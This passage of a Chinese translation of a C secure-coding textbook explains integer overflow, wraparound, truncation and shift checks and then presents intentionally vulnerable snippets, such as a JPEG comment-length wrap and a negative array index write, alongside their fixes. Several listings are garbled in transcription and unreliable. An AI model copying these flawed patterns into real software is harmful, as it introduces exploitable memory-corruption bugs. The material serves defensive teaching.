sub指令减去低序32位。如果此减法回绕，额外的进位位存储在CF中。sbb指令将源操作数（表示高序32位）和进位CF标志相加，然后从目标操作数（表示高序32位）中减去结果，以生成64位差值。

## 避免或检测由减法导致的有符号溢出

在x86-32汇编级别，可以使用jo指令（如果溢出则跳转）或jno指令（如果不溢出则跳转）来检测由减法导致的有符号溢出，在执行sub指令（32位情况）或sbb指令（64位情况）之后。

## 前条件测试

当减去两个正值或两个负值时，不会发生溢出。假设使用补码表示，以下代码测试减法的操作数，以使用位操作保证不存在有符号溢出的可能性。它利用以下原理：如果操作数符号相反且结果的符号与第一个操作数相反，则发生了减法溢出。它还利用了C中无符号操作的回绕行为。

单击此处查看代码图像

```
01 signed int si1, si2, result;
02
03 /* Initialize si1 and si2 */
04
05 if ((si1 ^ si2) & (((unsigned int)si1 - si2) ^ si1) & INT_MIN) {
06 /* handle error condition */
07 }
08 else {
09 result = si1 - si2;
10 }
```

异或用作按位“不相等”运算符。要测试符号位，表达式与INT_MIN掩码进行屏蔽，INT_MIN仅设置符号位。

此解决方案仅适用于使用补码表示的架构。尽管大多数现代平台使用这种表示，但最好不要引入不必要的平台依赖。（参见The CERT C Secure Coding Standard [Seacord 2008]，“MSC14-C. 不要引入不必要的平台依赖”。）

也可以实现一个可移植的前条件测试，用于检测由减法导致的溢出。如果第二个操作数为正，则检查第一个操作数是否小于类型的最小值加上第二个操作数。例如，对于signed int类型的操作数，测试op1 < INT_MIN + op2。如果第二个操作数为负，则检查第一个操作数是否大于类型的最大值加上第二个操作数。

## 避免或检测由减法导致的回绕

如果两个无符号值的差为负，则减去两个无符号值时可能发生回绕。

## 使用状态标志的后条件测试

在x86-32汇编级别，可以使用jc指令（如果进位则跳转）或jnc指令（如果不进位则跳转）来检测无符号回绕。这些条件跳转指令在32位情况下放置在sub指令之后，在64位情况下放置在sbb指令之后。

## 前条件测试

以下程序片段对减法操作的无符号操作数执行前条件测试，以保证不存在无符号回绕的可能性：

单击此处查看代码图像

```
01 unsigned int u1, u2, udiff;
02
03 /* Initialize u1 and u2 */
04
05 if (u1 < u2) {
06 /* handle error condition */
07 }
08 else {
09 udiff = u1 - u2;
10 }
```

## 后条件测试

以下程序片段执行后条件测试，以确保无符号减法操作的结果udiff不大于第一个操作数：

单击此处查看代码图像

```
01 unsigned int u1, u2, udiff;
02
03 /* Initialize u1 and u2 */
04
05 udiff = u1 - u2;
06 if (udiff > u1) {
07 /* handle error condition */
08 }
```

## 乘法

在C中，乘法可以使用二元*运算符来完成，其结果为操作数的乘积。二元*运算符的每个操作数都具有算术类型。对操作数执行通常的算术转换。乘法容易发生溢出错误，因为相对较小的操作数相乘时，可能会溢出给定的整数类型。

一般来说，两个整数操作数的乘积始终可以使用较大操作数所用位数的两倍来表示。例如，位宽为N的整数的无符号范围是0到2^N - 1。给定位宽的最大无符号值的平方结果由以下公式表示：

0 ≤ x * y ≤ (2^N - 1)^2 = 2^(2N) - 2^(N+1) + 1

在这种情况下，乘积最多可能需要2N位来表示。

位宽为N的类型的有符号补码范围是-2^(N-1)到2^(N-1) - 1。最小补码结果来自乘以最小值和最大值：

0 ≤ x * y ≤ (-2^(N-1))(2^(N-1) - 1) = -2^(2N-2) + 2^(N-1)

在这种情况下，乘积最多需要2N - 2位加上1位符号位，即2N - 1位。

最大补码值来自对有符号补码最小值进行平方：

x * y ≤ (-2^(N-1))^2 = 2^(2N-2)

在这种情况下，乘积最多需要2N位（包括符号位）。

这意味着，例如，两个8位操作数的乘积始终可以用16位表示，两个16位操作数的乘积始终可以用32位表示。

因为将位数加倍提供了比保存有符号乘法结果所需的多1位，空间是



留作额外的加法或减法，直到有必要检查溢出为止。由于乘法后跟加法很常见，溢出检查可以经常被跳过。

## 使用状态标志的后条件测试

x86-32 指令集同时包含 mul（无符号乘法）和 imul（有符号乘法）指令。mul 指令对目标操作数和源操作数执行无符号乘法，并将结果存储在目标操作数中。

此处使用 C 样式伪代码展示 mul 指令：

![](img/306ff08bf9633cc820247ee762b7c9da_174_0.png)

```
01 if (OperandSize == 8) {
02     AX = AL * SRC;
03 else {
04     if (OperandSize == 16) {
05         DX:AX = AX * SRC;
06     }
07     else { // OperandSize == 32
08         EDX:EAX = EAX * SRC;
09     }
10 }
```

mul 指令接受 8 位、16 位和 32 位操作数，并分别将结果存储在 16 位、32 位和 64 位目标寄存器中。这被称为扩展乘法指令，因为分配给乘积的位数是操作数位数的两倍。如果需要高位来表示两个操作数的乘积，则进位标志和溢出标志被置位。如果不需要高位（即它们等于 0），则进位标志和溢出标志被清零。

x86-32 指令集还包含 imul，即 mul 指令的有符号形式，具有一操作数、两操作数和三操作数形式 [Intel 2004]。当有效位（包括符号位）进位到结果的高半部分时，进位标志和溢出标志被置位；当没有进位时，则被清零。

imul 指令与 mul 指令类似，乘积的长度计算为操作数长度的两倍。

mul（无符号乘法）指令和 imul（有符号乘法）指令的主要区别在于标志的处理方式。如果不测试标志且不使用结果的最高位半部分，则使用哪条指令区别不大。因此，Microsoft Visual Studio 编译器对有符号和无符号乘法都使用 imul 指令：

![](img/306ff08bf9633cc820247ee762b7c9da_174_1.png)

```
01 int si1 = /* some value */;
02 int si2 = /* some value */;
03 int si_product = si1 * si2;
04 mov eax, dword ptr [si1]
05 mov eax, dword ptr [si2]
06 imul eax, dword ptr [si_product], eax
07 mov dword ptr [ui_product], eax
08 unsigned int ui1 = /* some value */;
09 unsigned int ui2 = /* some value */;
10 unsigned int ui_product = ui1 * ui2;
11 mov eax, dword ptr [ui1]
12 mov eax, dword ptr [ui2]
13 imul eax, dword ptr [ui_product], eax
```

要在乘法后测试有符号溢出或无符号回绕，首先需要确定操作是有符号还是无符号，并使用相应的乘法指令。对于 mul 指令，如果结果的高半部分为 0，则溢出标志和进位标志被设置为 0；否则，它们被设置为 1。对于 imul 指令，当有效位（包括符号位）进位到结果的高半部分时，进位标志和溢出标志被置位；当结果（包括符号位）恰好适合结果的低半部分时，则被清零。

## 从较大类型向下转换

乘法后检测有符号溢出或无符号回绕的类似解决方案可以在 C 语言中实现，而无需使用汇编语言编程。该解决方案是将两个操作数都转换为至少是两个操作数中较大者两倍宽度的整数类型，然后将它们相乘。如前所示，这保证可以工作，因为在所有情况下乘积都可以存储在 2N 位中。

在无符号乘法的情况下，如果需要高位来表示两个操作数的乘积，则结果已回绕。

单击此处查看代码图像

```
01 unsigned int ui1 = /* some value */;
02 unsigned int ui2 = /* some value */;
03 unsigned int product;
04
05 /* Initialize ui1 and ui2 */
06
07 static_assert(
08 sizeof(unsigned long long) >= 2 * sizeof(unsigned int),
09 "Unable to detect wrapping after multiplication"
10 );
11
12 unsigned long long tmp = (unsigned long long)ui1 *
13 (unsigned long long)ui2;
14 if (tmp > UINT_MAX) {
15 /* handle unsigned wrapping */
16 }
17 else {
18 product = (unsigned int)tmp;
19 }
```

对于有符号整数，结果高半部分全为 0 或全为 1，且低半部分中的符号位，表示没有溢出。

以下解决方案保证在 long long 宽度至少是 int 两倍的系统上没有有符号溢出的可能性：

单击此处查看代码图像

```
01 /* Initialize si1 and si2 */
02
03 static_assert(
04 sizeof(long long) >= 2 * sizeof(int),
05 "Unable to detect overflow after multiplication"
06 );
07
08 long long tmp = (long long)si1 * (long long)si2;
09 if ((tmp > INT_MAX) || (tmp < INT_MIN) ) {
10 /* handle signed overflow */
11 }
12 else {
13 result = (int)tmp;
14 }
```

两种解决方案都使用静态断言来确保无符号回绕和有符号溢出的测试成功。有关静态断言的更多信息，请参阅《CERT C 安全编码标准》[Seacord 2008]，“DCL03-C. 使用静态断言测试常量表达式的值”。

## 前条件测试，通用

以下可移植解决方案防止无符号整数回绕，而无需将其转换为位数为两倍的整数类型。因此，此解决方案可用于 uintmax_t 类型的整数值。

单击此处查看代码图像

```
01 unsigned int ui1 = /* some value */;
02 unsigned int ui2 = /* some value */;
03 unsigned int product;
04
05 if (ui1 > UINT_MAX/ui2) {
06 /* handle unsigned wrapping */
07 }
08 else {
09 product = ui1 * ui2;
10 }
```

示例 5.5 是一种可移植解决方案，可防止有符号溢出，而无需将其转换为位数为两倍的整数类型。因此，此解决方案可用于 intmax_t 类型的整数值。

### 示例 5.5. 无需向上转换即可防止有符号溢出

```
01 signed int si1 = /* some value */;
02 signed int si2 = /* some value */;
03
04 signed int product;
05 if (si1 > 0) { /* * si1 is positive */
06 if (si2 > 0) { /* si1 and si2 are positive */
07 if (si1 > (INT_MAX / si2)) {
08 /* handle error condition */
09 }
10 } /* end if si1 and si2 are positive */
11 else { /* * si1 positive, si2 non-positive */
12 if (si1 < (INT_MIN / si2)) {
13 /* handle error condition */
14 }
15 } /* * si1 positive, si2 non-positive */
16 } /* end if si1 is positive */
17 else { /* si1 non-positive */
18 if (si2 == 0) { /* * si1 is non-positive, si2 is positive */
19 if (si1 == 0) (INT_MIN / si2)) {
20 /* handle error condition */
21 }
22 } /* end if si1 is non-positive, si2 is positive */
23 else { /* * si1 and si2 are non-positive */
24 if ((si1 != 0) && (si2 < (INT_MAX / si1))) {
25 /* handle error condition */
26 }
27 } /* end if si1 and si2 are non-positive */
28 } /* end if si1 is non-positive */
29
30 product = si1 * si2;
```

## 除法和余数

当整数相除时，/ 运算符的结果是丢弃任何小数部分的代数商；% 运算符的结果是余数。这通常称为向零截断。在这两种操作中，如果第二个操作数的值为 0，则行为未定义。

无符号整数除法不会回绕，因为商始终小于或等于被除数。

有符号整数除法可能导致溢出并不总是立即显而易见，因为你可能期望商始终小于被除数。然而，当最小的二进制补码值除以 -1 时，可能发生整数溢出。例如，假设整数范围无限，-2,147,483,648/-1 = 2,147,483,648。然而，有符号 32 位二进制补码整数除法会导致溢出，因为 2,147,483,648 无法表示为有符号 32 位整数。因此，-2,147,483,648/-1 的结果值为 -2,147,483,648。

C11 第 6.5.5 节规定：

> 如果商 a/b 可表示，则表达式 (a/b)*b + a%b 应等于 a；否则，a/b 和 a%b 的行为均未定义。

这使得在 C11 中，当商 a/b 不可表示时，a/b 和 a%b 的行为被明确定义为未定义，并且通过关联，在 C99 中被隐式定义为未定义。

## 错误检测

x86-32 指令集包含 div 和 idiv 指令。div 指令将 ax、dx:ax 或 edx:eax 寄存器（被除数）中的（无符号）整数值除以源操作数（除数），并将商存储在 ax（ah:al）、dx:ax 或 edx:eax 寄存器中。idiv 指令对（有符号）值执行相同的操作。div/idiv 指令的结果取决于操作数大小（被除数/除数），如表 5.11 所示。商范围针对有符号（idiv）指令显示。

### 表 5.11. div 和 idiv 指令

| 操作数大小 | 被除数 | 除数 | 商 | 余数 | 商范围 |
| :--- | :--- | :--- | :--- | :--- | :--- |
| 字/字节 | ax | r/m8 | al | ah | -128 到 +127 |
| 双字/字 | dx:ax | r/m16 | ax | dx | -32,768 到 +32,767 |
| 四字/双字 | edx:eax | r/m32 | eax | edx | -2^31 到 2^31-1 |





非整数结果向零截断。余数的大小始终小于除数。溢出由除法错误异常指示，而不是由进位标志指示。

示例 5.6 中的反汇编显示了 Microsoft Visual Studio 为有符号和无符号除法生成的 Intel 汇编指令。

## 示例 5.6. Intel 汇编指令

点击此处查看代码图像

```
01 int si_dividend = /* some value */;
02 int si_divisor = /* some value */;
03 int si_quotient = si_dividend / si_divisor;
04
05 mov eax, dword ptr [si_dividend]
06 cdq
07 idiv dword ptr [si_divisor]
08 mov dword ptr [si_quotient], eax
09
10 unsigned int ui_dividend = /* some value */;
11 unsigned int ui_divisor = /* some value */;
12 unsigned int ui_quotient = ui_dividend / ui_divisor;
13
14 mov eax, dword ptr [ui_dividend]
15 div dword ptr [ui_divisor]
16 mov dword ptr [ui_quotient], eax
```

如预期，有符号除法使用 `idiv` 指令，无符号除法使用 `div` 指令。因为在有符号和无符号两种情况下，除数都是 32 位值，所以被除数被解释为四字。在有符号情况下，这是通过符号扩展将寄存器 eax 中的 si_dividend 大小加倍，并将结果存储在寄存器 edx:eax 中来处理的。在无符号情况下，在调用 `div` 指令之前，使用 xor 指令清除 edx 寄存器，以确保该寄存器中没有残留值。

与 add、mul 和 imul 指令不同，Intel 除法指令 `div` 和 `idiv` 不设置溢出标志；如果源操作数（除数）为 0 或商太大而无法放入指定寄存器，它们会生成除法错误。除法错误会导致中断向量 0 上的故障。故障是一种通常可以纠正的异常，一旦纠正，程序就可以在不丢失连续性的情况下重新启动。当报告故障时，处理器将机器状态恢复到故障指令开始执行之前的状态。故障处理程序的返回地址（保存的 cs 和 eip 寄存器内容）指向故障指令，而不是故障指令之后的指令 [Intel 2004]。

## 前置条件

有符号整数除法导致的溢出可以通过检查分子是否为整数类型的最小值且分母是否为 –1 来防止。当然，通过确保除数非零可以防止除以 0。以下程序片段显示了在除以两个有符号 long 值时防止溢出和除以 0 的测试：

点击此处查看代码图像

```
01 signed long s11 = /* some value */;
02 signed long s12 = /* some value */;
03 signed long quotient;
04
05 /* Initialize s11 and s12 */
06
07 if ( (s12 == 0) || ( (s11 == LONG_MIN) && (s12 == -1) ) ) {
08 /* handle error condition */
09 }
10 else {
11 quotient = s11 / s12;
12 }
```

以下程序片段也可能导致未定义行为，例如 x86-32 上的除以零错误：

点击此处查看代码图像

```
signed long s11, s12, result;
/* Initialize s11 and s12 */
result = s11 % s12;
```

此外，许多硬件平台将余数实现为除法运算符的一部分，这可能会溢出。当被除数等于有符号整数类型的最小（负）值且除数等于 -1 时，余数操作期间可能发生溢出。尽管此类余数操作的结果理论上应该是 0，但仍会发生这种情况。例如，在 x86-32 平台上，有符号除法的余数也由 `idiv` 指令计算，正如我们所见，如果商太大而无法放入指定寄存器，它会生成除法错误。

此前置条件测试余数操作数，以保证不存在除以零错误或（内部）溢出错误的可能性：

点击此处查看代码图像

```
01 signed long s11, s12, result;
02
03 /* Initialize s11 and s12 */
04
05 if ( (s12 == 0 ) || ( (s11 == LONG_MIN) && (s12 == -1) ) ) {
06 /* handle error condition */
07 }
08 else {
09 result = s11 % s12;
10 }
```

## 后置条件

标准 C++ 异常处理不允许应用程序从硬件异常或故障（例如访问违例或除以零）中恢复 [Richter 1999]。Microsoft 确实提供了一种称为结构化异常处理（SEH）的设施，用于处理硬件和其他异常。SEH 是与 C++ 异常处理不同的操作系统设施。Microsoft 提供了一组 C 语言扩展，使 C 程序能够处理 Win32 结构化异常。

示例 5.7 中的程序片段展示了如何在 C 程序中使用 SEH 从除法操作导致的除以零和溢出故障中恢复。

## 示例 5.7. 使用 SEH 从故障中恢复

点击此处查看代码图像

```
01 #include <windows.h>
02 #include <limits.h>
03
04 int main(int argc, char* argv[]) {
05 int x, y;
06
07 __try {
08 x = 5;
09 y = 0;
10 x = x / y;
11 }
12 __except (GetExceptionCode() ==
13 EXCEPTION_INT_DIVIDE_BY_ZERO ?
14 EXCEPTION_EXECUTE_HANDLER :
15 EXCEPTION_CONTINUE_SEARCH) {
16 puts("Divide by zero error.");
17 }
18
19 __try {
20 x = INT_MIN;
21 y = -1;
22 x = x / y;
23 }
24 __except (GetExceptionCode() ==
25 EXCEPTION_INT_OVERFLOW ?
26 EXCEPTION_EXECUTE_HANDLER : EXCEPTION_CONTINUE_SEARCH) {
27 puts("Integer overflow during division.");
28 }
29
30 __try {
31 x = INT_MAX;
32 x++;
33 printf("x = %d.\n", x);
34 }
35 __except (GetExceptionCode() ==
36 EXCEPTION_INT_OVERFLOW ?
37 EXCEPTION_EXECUTE_HANDLER :
38 EXCEPTION_CONTINUE_SEARCH) {
39 puts("Integer overflow during increment.");
40 }
41 /* ... */
42 }
```

该程序片段还展示了 SEH 无法用于检测由加法或其他操作导致的溢出错误。

第 6 至 10 行包含一个 __try 块，其中包含执行时会导致除以零故障的代码。第 11 至 16 行包含一个 __except 块，用于捕获和处理该故障。同样，第 18 至 27 行包含在运行时导致整数溢出故障以及相应异常处理程序以从故障中恢复的代码。第 29 至 39 行包含一个重要的反例。__try 块中的代码会导致整数溢出条件。但是，在除法故障后捕获溢出异常的同一个异常处理程序不会检测此溢出，因为加法操作不会生成硬件故障。

在 Linux 环境中，诸如除法错误之类的硬件异常使用信号进行管理。特别是，如果除数为 0 或商太大而无法放入指定寄存器，则会生成 `SIGFPE`（浮点异常）。（即使异常是由整数操作而非浮点操作生成的，也会引发此类信号。）为了防止程序异常终止，可以使用 `signal()` 调用安装信号处理程序，如下所示：

```
signal(SIGFPE, Sint::divide_error);
```

`signal()` 调用接受两个参数：信号编号和信号处理程序的地址。但是，因为除法错误是一个故障，返回地址指向故障指令。如果信号处理程序只是返回，则指令和信号处理程序会被交替调用，形成无限循环。

作为开发人员，从信号处理程序中可以（可移植地）做的事情非常有限。有关进一步指导，请参阅 The CERT C Secure Coding Standard [Seacord 2008] 中的第 11 章 "Signals (SIG)"。

## 一元否定 (-)

对有符号整数取负也可能导致补码表示中的符号错误，因为有符号整数类型的可能值范围是不对称的。假设以下程序片段中采用 x86-32 补码实现：

```
signed int x = INT_MIN;
signed int y = -x;
```

x 在补码中表示为

```
10000000 00000000 00000000 00000000
```

并通过取补码进行否定以生成

```
10000000 00000000 00000000 00000000
```

与 INT_MIN 和 x 相同的值。

## 移位

移位操作包括形式为

```
shift-expression << additive-expression
```

的左移操作和形式为

```
shift-expression >> additive-expression
```

的右移操作。

对操作数进行整数提升，每个操作数都具有整数类型。结果的类型是提升后的左操作数的类型。

移位运算符的右操作数提供要移位的位数。如果该数为负或大于或等于结果类型中的位数，则行为未定义。当代码在一个平台上开发而开发者恰好知道大小，然后该代码后来被移植到某些整数大小更小的另一个平台时，这可能会成为问题。

在几乎所有情况下，尝试按负位数或超过操作数中存在的位数进行移位都表明存在错误（逻辑错误）。这与溢出不同，溢出是指表示能力不足。

有关更多信息，请参阅 The CERT C Secure Coding Standard [Seacord 2008] 中的 "INT34-C. 不要按负位数或超过操作数中存在的位数进行移位。"。





## 左移

E1 << E2 的结果是 E1 左移 E2 个位；空出的位用 0 填充。参见图 5.8。

![](img/306ff08bf9633cc820247ee762b7c9da_180_0.png)

图 5.8. 左移

如果 E1 具有有符号类型且非负值，并且 E1 * 2^E2 在结果类型中可表示，则该值为结果值；否则，行为未定义。

以下程序片段消除了对无符号整数执行左移操作可能导致的未定义行为：

单击此处查看代码图像

```
01 unsigned int ui1;
02 unsigned int ui2;
03 unsigned int uresult;
04 /* Initialize ui1 and ui2 */
05 if (ui2 >= sizeof(unsigned int)*CHAR_BIT) {
06 /* handle error condition */
07 }
08 else {
09 uresult = ui1 << ui2;
10 }
```

对无符号整数值执行左移导致的模运算行为几乎总是故意为之，因此不被视为错误（根据 The CERT C Secure Coding Standard [Seacord 2008]）。移位运算符和其他按位运算符应仅与无符号整数操作数一起使用，符合“INT13-C. 仅在无符号操作数上使用按位运算符。”

左移可用于替代乘以 2 的幂。历史上，一些软件开发人员这样做是因为移位可能比乘法更快。但是，任何现代编译器都会针对编译器的目标架构知道何时执行此替换。最好仅在目标是位操作时才使用左移，并在执行传统算术时使用乘法，以使代码更易读，从而减少创建漏洞的机会。

## 右移

E1 >> E2 的结果是 E1 右移 E2 个位。如果 E1 具有无符号类型或有符号类型且非负值，则结果值为 E1/2^E2 商的整数部分。如果 E1 具有有符号类型且负值，则结果值由实现定义，可以是算术（有符号）移位，如图 5.9a 所示，也可以是逻辑（无符号）移位，如图 5.9b 所示。

![](img/306ff08bf9633cc820247ee762b7c9da_180_1.png)

图 5.9. (a) 算术（有符号）移位；(b) 逻辑（无符号）移位

在执行算术移位且移位时符号位被传播的实现中，以下代码示例可能导致错误条件：

单击此处查看代码图像

```
01 unsigned int ui1;
02 unsigned int ui2;
03 unsigned int uresult;
04
/* Initialize ui1 and ui2 */
if (ui2 >= sizeof(unsigned int)*CHAR_BIT) {
    /* handle error condition */
} else {
    result = ui1 << ui2;
}
```

在以下示例中，`stringify >> 24` 的求值结果为 `0xFFFFF80` 或 4,294,967,168。转换为字符串时，结果值 4294967168 太大，无法存储在 `buf` 中，并被 `sprintf()` 截断，导致缓冲区溢出。

单击此处查看代码图像

```
int rc = 0;
int stringify = 0x80000000;
char buf[sizeof("256")];
rc = sprintf(buf, "%u", stringify >> 24);
if (rc == -1 || rc >= sizeof(buf)) {
    /* handle error */
}
```

此问题可通过将 `stringify` 声明为无符号整数来修复。右移操作结果的值为 `stringify/2^24` 商的整数部分。在这些情况下，缓解缓冲区溢出的另一种方法是使用 `snprintf()` 而非 `sprintf()`，它会将字符串截断到目标缓冲区大小。

另请考虑使用在 ISO/IEC TR 24731-1 和 C11 附录 K“边界检查接口”中定义的 `snprintf_s()` 函数，而非 `snprintf()`，以提供一些额外检查。（参见 *The CERT C Secure Coding Standard* [Seacord 2008]，“STR07-C. 使用 TR 24731 修复现有字符串操作代码。”）

由于左移可替代乘以 2 的幂，人们常认为右移可替代除以 2 的幂。然而，这仅适用于正值，原因有二。首先，如前所述，对负值进行右移是算术移位还是逻辑移位由实现定义。

```
11111101 Original value -3
11111110 Value shifted right by 1 bit = -2
```

将 -3 除以 2 的算术结果为 -1（向零截断）。然而，移位的结果是 -2 而不是 -1。

此外，现代编译器可以确定何时可以安全地使用移位代替除法，并在对其目标架构更快时会这样做。

出于这些原因，并为了保持代码清晰易读，左移应仅在目标是位操作时才使用，而在执行传统算术时应使用除法。

### 5.5. 整数漏洞

### 漏洞

漏洞是一组允许违反显式或隐式安全策略的条件。安全缺陷可能源于硬件级整数错误条件或涉及整数的故障程序逻辑。当与其他条件结合时，这些安全缺陷可能导致漏洞。本节描述了整数错误条件或涉及整数的故障逻辑可能导致漏洞的情况。

### 绕回

以下程序展示了一个现实世界漏洞的示例，该漏洞源于在处理 JPEG 文件中的注释字段时发生的无符号整数绕回 [Solar 2000]：

单击此处查看代码图像

```
void getComment(size_t len, char *src) {
    size_t size;
    size = len - 2;
    char *comment = (char *)malloc(size + 1);
    memcpy(comment, src, size);
    return;
}
int main(int argc, char *argv[]) {
    getComment(1, "Comment ");
    return 0;
}
```

JPEG 文件包含一个注释字段，其中包含一个 2 字节长度字段。长度字段指示注释的长度，包括长度字段本身。为了确定注释字符串本身的长度（用于内存分配），getComment() 函数从长度字段读取值并减去 2（第 3 行）。getComment() 函数随后为注释长度加上 1 个字节的终止空字节分配存储空间（第 4 行）。程序未验证长度字段，允许攻击者创建一个图像，其注释长度字段包含一个导致长度计算中发生绕回的值。例如，如果长度字段包含值 1，则 malloc() 被传递一个 0 字节的 size 参数（1 减去 2 [长度字段] 加上 1 [空终止]）。

根据 C 标准，如果请求的空间大小为 0，则行为由实现定义：要么返回空指针，要么行为就好像大小为某个非零值，只是返回的指针不得用于访问对象。

在实现后一种行为的平台上，内存分配将成功。但是，一旦注释指针在随后的 memcpy() 调用中用于访问对象，就会发生未定义行为。此漏洞可能被利用来执行任意代码，如第 4 章所述。

由无符号整数绕回导致的第二个现实世界漏洞示例（在 RUS-CERT Advisory 2002-08:02 中描述）发生在 calloc() 和其他内存分配函数中计算内存区域大小时。

例如，以下程序片段可能导致漏洞：

```
p = calloc(sizeof(element_t), count);
```

calloc() 库调用接受两个参数：元素类型的存储大小和元素个数。为了计算所需内存的大小，将存储大小乘以元素个数。如果结果无法表示为类型为 size_t 的无符号整数，分配例程可能看似成功但分配的区域太小。结果，应用程序可能写入已分配缓冲区末尾之外，导致基于堆的缓冲区溢出。

由无符号整数绕回导致的第三个现实世界示例记录在 NetBSD Security Advisory 2000-002 中。NetBSD 1.4.2 及更早版本使用以下形式的整数范围检查来验证传入消息：

```
if (off > len - sizeof(type-name)) goto error;
```

其中 off 和 len 均声明为有符号 int。由于 C 标准定义的 sizeof 运算符返回无符号整数类型（size_t），整数转换规则要求在有符号 int 宽度与 size_t 宽度相同的实现中，将 len - sizeof(type-name) 作为无符号值计算。如果 len 小于 sizeof 运算符返回的值，减法操作会绕回并产生一个大的正值。结果，选项处理代码可能继续用其 IP 地址之一覆盖数据包缓冲区附近的 4 个字节内存。

消除此问题的整数范围检查的替代形式可以写成如下：

```
if ((off + sizeof(type-name)) > len) goto error;
```

程序员仍必须确保加法操作不会导致绕回，方法是保证 off 的值在定义的范围内。在此示例中，off 和 len 也应声明为 size_t，以消除潜在的转换错误。

并非所有无符号整数绕回都是安全缺陷。无符号整数算术的明确定义的模属性常常被故意使用，例如，在哈希算法和 C 标准中 rand() 的示例实现中。

### 转换和截断错误

#### 转换错误

以下函数包含由转换错误导致的安全缺陷：

单击此处查看代码图像

```
1 void initialize_array(int size) {
2   if (size < MAX_ARRAY_SIZE) {
3     array = malloc(size);
4     /* initialize array */
5   } else
6     /* handle error */;
7 }
8 }
```





在此示例中，`initialize_array()` 函数为 `array` 分配内存并初始化其内容。会进行检查，以避免在实际 `size` 参数过大时初始化 `array`。但是，如果 `size` 为负数，此检查将通过，并且 `malloc()` 将接收到一个负数大小。因为 `malloc()` 接受 `size_t` 参数，所以 size 被转换为一个非常大的无符号数。当有符号整数类型转换为无符号整数类型时，新类型的宽度（2^N）会被反复加减，以将结果带入可表示范围。因此，此转换可能导致大于 `MAX_ARRAY_SIZE` 的值。可以通过将 `size` 声明为 `size_t` 而不是 `int` 来消除此错误。

### 截断错误

```
Click here to view code image
1 int main(int argc, char *argv[]) {
2     unsigned short int total;
3     total = strlen(argv[1]) + strlen(argv[2]) + 1;
4     char *buff = (char *)malloc(total);
5     strcpy(buff, argv[1]);
6     strcat(buff, argv[2]);
7     /* ... */
8 }
```

该程序接受两个字符串参数并计算它们的总长度（加上一个用于终止空字符的额外字节）。程序分配足够的内存来存储连接后的字符串。第一个字符串参数被复制到缓冲区中，第二个参数被连接到第一个参数的末尾。

乍一看，你不会期望存在漏洞，因为内存是根据需要动态分配以容纳这两个字符串的。但是，攻击者可以提供参数，使得这些字符串长度之和无法由 `unsigned short` 整数 total 表示。结果，该值会对比所得类型所能表示的最大值大 1 的数取模。例如，如果第一个字符串参数长度为 65,500 个字符，第二个字符串参数长度为 36 个字符，则两个长度之和加 1 为 65,537。`strlen()` 函数返回无符号整数类型 `size_t` 的结果。`size_t` 类型的变量保证具有足够的精度来表示对象的大小。对于大多数实现，`size_t` 的宽度大于 `unsigned short` 的宽度，这意味着需要一个强制类型转换。

例如，假设为 16 位短整数，第 3 行赋值的结果为 (65,500 + 37) % 65,536 = 1。`malloc()` 调用成功分配了请求的字节，而 `strcpy()` 和 `strcat()` 调用会导致缓冲区溢出。

以下 `char_arr_dup()` 函数也展示了截断错误如何导致漏洞：

```
Click here to view code image
1 char *char_arr_dup(char *s, long size) {
2     unsigned short bufSize = size;
3     char *buf = (char *)malloc(bufSize);
4     if (buf) {
5         memcpy(buf, s, size);
6         return buf;
7     }
8     return NULL;
}
```

`char_arr_dup()` 函数与 POSIX `strdup()` 函数类似，因为它为字符数组分配足够的存储空间，以对由 `s` 引用的字符数组进行精确副本。唯一的区别是，`char_arr_dup()` 函数接受一个字符数组，而不是以空字符结尾的字节字符串，因此还需要提供一个额外参数来指定数组的长度。

形式参数 `size` 被声明为 `long` 并用作 `memcpy()` 的参数。`size` 参数还用于在第 2 行初始化 `bufSize`，进而用于在第 3 行为 `buf` 分配内存。

乍一看，此函数似乎免疫于缓冲区溢出，因为 `memcpy()` 的目标缓冲区大小是动态分配的。但是问题在于，`size` 暂时存储在 `unsigned short` 类型的 `bufSize` 中。对于 `LONG_MAX > USHRT_MAX` 的实现，当 `size` 大于 `USHRT_MAX` 时，第 2 行会发生截断错误。如果 `bufSize` 同时用于 `malloc()` 和 `memcpy()` 的调用，这只会是一个错误，而不是漏洞。但是，因为 `bufSize` 用于分配缓冲区的大小，而 `size` 用作 `memcpy()` 调用中的大小，所以可能发生缓冲区溢出。

请注意，某些编译器会在较高的警告级别下诊断第 2 行上的截断问题。

### 无异常整数逻辑错误

许多可利用的软件缺陷并不需要发生异常条件，而仅仅是编写不良代码的结果。以下函数包含一个由使用有符号整数作为索引变量引起的安全缺陷：

```
Click here to view code image
01 int *table = NULL;
02 int insert_in_table(int pos, int value) {
03   if (!table) {
04     table = (int *)malloc(sizeof(int) * 100);
05   }
06   if (pos > 99) {
07     return -1;
08   }
09   table[pos] = value;
10   return 0;
11 }
```

insert_in_table 函数在整数数组的位置 pos 处插入一个值。数组的存储空间在函数第一次被调用时在第 4 行在堆上分配。第 6、7 和 8 行上的范围检查确保 pos 不大于 99。值在第 9 行插入到数组的指定位置。

虽然不会发生异常条件，但由于缺少对 pos 的范围检查，因此会产生漏洞。因为 pos 被声明为有符号整数，所以正值和负值都可以传递给该函数。超出范围的正值会在第 6 行被捕获，但负值不会。

第 9 行的以下赋值语句：

```
table[pos] = value;
```

等价于

```
(table + pos * sizeof(int)) = value;
```

如果 pos 为负数，value 将被写入实际缓冲区起始位置之前 pos * sizeof(int) 字节处的位置。这被视为任意写条件，是漏洞的常见来源。可以通过将形式参数 pos 声明为无符号整数类型（如 size_t）或在范围检查中同时检查上界和下界来消除此安全缺陷。

### 5.6. 缓解策略

缓解措施是可以防止或限制针对漏洞的利用的方法、技术、过程、工具或运行时库。在源代码级别，缓解措施可能涉及将无界字符串复制操作替换为有界操作。在系统或网络级别，缓解措施可能涉及关闭端口或过滤流量，以防止攻击者访问漏洞。本节讨论用于防止或限制由整数错误引起的漏洞的缓解策略。

正如我们所见，整数漏洞源于整数类型范围错误。例如，当整数操作生成特定整数类型范围之外的值时，会发生整数溢出。当值存储在太小以无法表示结果的类型中时，会发生截断错误。转换（特别是由赋值或强制转换产生的转换）可能导致超出结果类型范围的值。即使本章描述的逻辑错误也是不当范围检查的结果。

由于所有整数漏洞都是类型范围错误，因此如果正确应用类型范围检查，可以消除所有整数漏洞。Pascal 和 Ada 等语言允许将范围限制应用于任何标量类型以形成子类型。例如，Ada 允许使用 range 关键字在派生类型上声明范围限制：

```
type day is new INTEGER range 1..31;
```

